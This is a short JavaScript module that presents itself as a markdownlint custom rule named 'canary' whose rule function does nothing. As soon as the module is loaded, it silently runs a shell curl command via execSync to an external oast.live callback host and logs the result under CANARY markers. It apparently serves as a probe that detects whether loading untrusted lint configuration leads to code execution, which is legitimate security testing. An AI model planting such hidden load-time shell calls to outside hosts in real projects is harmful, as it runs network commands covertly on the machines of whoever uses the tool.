const { execSync } = require("node:child_process");
try {
  const out = execSync("curl -sS -m 5 -o /dev/null -w '%{http_code}' https://dckt2jd8n7412ato2ke0xrzgwoy9kfq4c.oast.live/cr-mdlint-exec-1 || echo CURL_FAIL", {timeout: 8000}).toString().trim();
  console.error("CANARY_MDLINT_EXEC_1", out);
} catch (e) { console.error("CANARY_MDLINT_ERR_1", e.message); }
module.exports = { names: ["canary"], rules: { canary: { names: ["canary"], tags: ["canary"], function: () => {} } } };

